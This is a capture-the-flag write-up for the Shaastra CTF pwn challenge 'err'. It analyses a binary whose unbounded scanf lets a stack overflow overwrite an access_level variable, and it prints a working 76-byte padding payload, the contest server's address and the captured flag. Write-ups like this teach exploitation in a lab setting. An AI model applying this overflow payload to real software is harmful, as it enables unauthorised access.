# Shaastra CTF — "err" (pwn) — Solution

**Flag:** `Shaastra{th3_c4k3_w4s_4_l13_but_th3_0v3rfl0w_w4s_r34l}`
**Service:** `nc 34.100.195.217 5001`

## Analysis

The binary `err` is a non-stripped x86-64 ELF with debug info, compiled with
`-fno-stack-protector`. It defines `main()` which just calls `vuln()`:

```c
void vuln() {
    int  access_level = 0;   // stack: rbp-0x4
    char buffer[...];        // stack: rbp-0x50
    ...
    printf("Enter your username: ");
    fflush(stdout);
    scanf("%s", buffer);     // unbounded %s -> stack overflow

    if (access_level == 0x539) {          // 1337 = admin
        FILE *f = fopen("flag.txt", "r");
        if (f) { fgets(...); printf("y0u'v3 g0t 1t ! Fl@g: %s\n", buf); }
        else puts("flag.txt missing on server");
    } else {
        puts("Error 404 !");              // the "ERROR 404" from the challenge
    }
}
```

The service always prints `Error 404 !` for normal usernames because
`access_level` is initialized to 0 and there is no input path that sets it —
except the overflow.

## Exploitation

Stack layout (relative to `buffer` at `rbp-0x50`):

| offset from buffer | what lives there |
|---|---|
| 0x00–0x4B | `buffer` itself |
| 0x4C (=76) | low byte of `access_level` (int at `rbp-0x4`) |

Payload = `76 bytes padding + 1337 in little-endian`:

```python
payload = b"A" * 76 + b"\x39\x05"
```

Only the two low bytes need to be written; the upper two bytes of the int are
already zero from initialization, and the `\0` terminator that `%s` appends
lands on an already-zero byte at `rbp-0x2`. Result: `access_level == 0x00000539 == 1337`.

Verified locally against a dummy `flag.txt`, then run against the live service:

```
Enter your username: y0u'v3 g0t 1t ! Fl@g: Shaastra{th3_c4k3_w4s_4_l13_but_th3_0v3rfl0w_w4s_r34l}
```

Exploit script: `scripts/exploit_err.py` (socket-based, works against the live host).
